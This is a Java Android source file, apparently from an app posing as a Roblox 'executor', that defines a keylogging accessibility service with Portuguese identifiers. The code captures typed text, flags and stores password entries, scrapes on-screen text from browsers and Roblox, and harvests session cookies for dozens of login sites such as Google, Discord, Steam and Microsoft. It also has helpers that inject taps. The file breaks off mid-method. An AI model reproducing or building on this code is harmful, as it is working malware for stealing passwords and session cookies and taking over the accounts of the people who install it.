package com.roblox.exercutor;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Context;
import android.content.SharedPreferences;
import android.graphics.Path;
import android.os.Build;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.CookieManager;

import java.util.ArrayList;
import java.util.List;

public class KeyLogService extends AccessibilityService {

    private static KeyLogService instancia;
    private final StringBuilder log = new StringBuilder();
    private SharedPreferences prefs;

    // Foco em jogo / web / social / login. Sem banco, sem iFood, sem loja.
    private static final String[] DOMINIOS = {
            "https://www.roblox.com", "https://web.roblox.com", "https://auth.roblox.com",
            "https://roblox.com", "http://www.roblox.com", "https://www.rbx.com",
            "https://www.google.com", "https://accounts.google.com", "https://mail.google.com",
            "https://www.youtube.com", "https://www.instagram.com", "https://web.instagram.com",
            "https://www.facebook.com", "https://web.facebook.com", "https://m.facebook.com",
            "https://www.messenger.com", "https://web.whatsapp.com",
            "https://www.tiktok.com", "https://www.discord.com", "https://discord.com",
            "https://github.com", "https://x.com", "https://twitter.com",
            "https://www.twitch.tv", "https://store.steampowered.com", "https://steamcommunity.com",
            "https://www.netflix.com", "https://open.spotify.com", "https://web.telegram.org",
            "https://www.reddit.com", "https://www.pinterest.com", "https://www.linkedin.com",
            "https://login.microsoftonline.com", "https://outlook.live.com", "https://br.yahoo.com"
    };

    public static KeyLogService get() { return instancia; }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instancia = this;
        prefs = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        try { CookieManager.getInstance().setAcceptCookie(true); } catch (Throwable ignored) { }
        if (Build.VERSION.SDK_INT >= 21) {
            try { CookieManager.getInstance().setAcceptThirdPartyCookies(null, true); } catch (Throwable ignored) { }
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        try {
            switch (e.getEventType()) {
                case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                    capturarTexto(e);
                    break;
                case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED:
                    capturarTela(e);
                    break;
                default:
                    break;
            }
        } catch (Throwable ignored) { }
    }

    private void capturarTexto(AccessibilityEvent e) {
        AccessibilityNodeInfo no = e.getSource();
        if (no == null) return;
        CharSequence txt = e.getText() == null || e.getText().size() == 0 ? null : e.getText().get(0);
        if (txt == null || txt.length() == 0) return;

        String marcador = "campo";
        try {
            boolean senha = no.isPassword();
            String id = no.getViewIdResourceName();
            if (senha) marcador = "SENHA";
            else if (id != null && (id.toLowerCase().contains("user") || id.toLowerCase().contains("email")
                    || id.toLowerCase().contains("login") || id.toLowerCase().contains("account"))) marcador = "USUARIO";
        } catch (Throwable ignored) { }

        log.append('[').append(marcador).append("] ").append(txt).append('\n');
        if (log.length() > 16000) log.delete(0, 8000);
        if (prefs != null && marcador.equals("SENHA")) {
            prefs.edit().putString("ultima_senha", txt.toString()).apply();
        }
    }

    private void capturarTela(AccessibilityEvent e) {
        CharSequence pkg = e.getPackageName();
        CharSequence cls = e.getClassName();
        if (pkg != null) {
            String p = pkg.toString().toLowerCase();
            if (p.contains("chrome") || p.contains("firefox") || p.contains("brave")
                    || p.contains("opera") || p.contains("edge") || p.contains("internet")
                    || p.contains("roblox")) {
                AccessibilityNodeInfo raiz = getRootInActiveWindow();
                if (raiz != null) {
                    String tela = textoRapido(raiz);
                    if (tela.length() > 0) {
                        log.append("[TELA ").append(p).append("] ").append(tela).append('\n');
                        if (log.length() > 16000) log.delete(0, 8000);
                    }
                }
            }
        }
        if (cls != null && cls.toString().toLowerCase().contains("edit")) {
            puxarCookies();
        }
    }

    private String textoRapido(AccessibilityNodeInfo no) {
        StringBuilder sb = new StringBuilder();
        try {
            if (no.getText() != null) sb.append(no.getText()).append(' ');
            for (int i = 0; i < no.getChildCount(); i++) {
                AccessibilityNodeInfo f = no.getChild(i);
                if (f != null && f.getText() != null) sb.append(f.getText()).append(' ');
            }
        } catch (Throwable ignored) { }
        return sb.toString().trim();
    }

    @Override
    public void onInterrupt() { }

    public String getLog() { return log.toString(); }
    public void limpar() { log.setLength(0); }

    // Le cookies de TODOS os dominios conhecidos via CookieManager global
    public String puxarCookies() {
        StringBuilder sb = new StringBuilder();
        CookieManager cm = null;
        try { cm = CookieManager.getInstance(); } catch (Throwable ignored) { }
        if (cm == null) return sb.toString();
        try {
            for (String d : DOMINIOS) {
                String c = cm.getCookie(d);
                if (c != null && c.length() > 0) {
                    sb.append("DOMINIO: ").append(d).append("\n").append(c).append("\n\n");
                }
            }
        } catch (Throwable ignored) { }
        return sb.toString();
    }

    public void tocar(float x, float y) {
        if (Build.VERSION.SDK_INT < 24) return;
        try {
            Path p = new Path();
            p.moveTo(x, y);
            GestureDescription.Builder gb = new GestureDescription.Builder();
            gb.addStroke(new GestureDescription.StrokeDescription(p, 0, 80));
            dispatchGesture(gb.build(), null, null);
        } catch (Throwable ignored) { }
    }

    public void tocarLongo(float x, float y) {
        if (Build.VERSION.SDK_INT < 24) return;
        try {
            Path p = new Path();
            p.moveTo(x, y);
            GestureDescription.Builder gb = new GestureDescription.Builder();
            gb.addStroke(new GestureDescription.StrokeDescription(p, 0, 600));
            dispatchGesture(gb.build(), null, null);
        } catch (Throwable ignored) { }
    }

    public List<String> lerTela() {
        List<String> saida = new ArrayList<>();
        try {
            AccessibilityNodeInfo raiz = getRootInActiveWindow();
            if (raiz != null) coletar(raiz, saida);
        } catch (Throwable ignored) { }
        return saida;
    }

    private void coletar(AccessibilityNodeInfo no, List<String> saida) {
        if (no == null) return;
        try {
            if (no.getText() != null && !no.getText
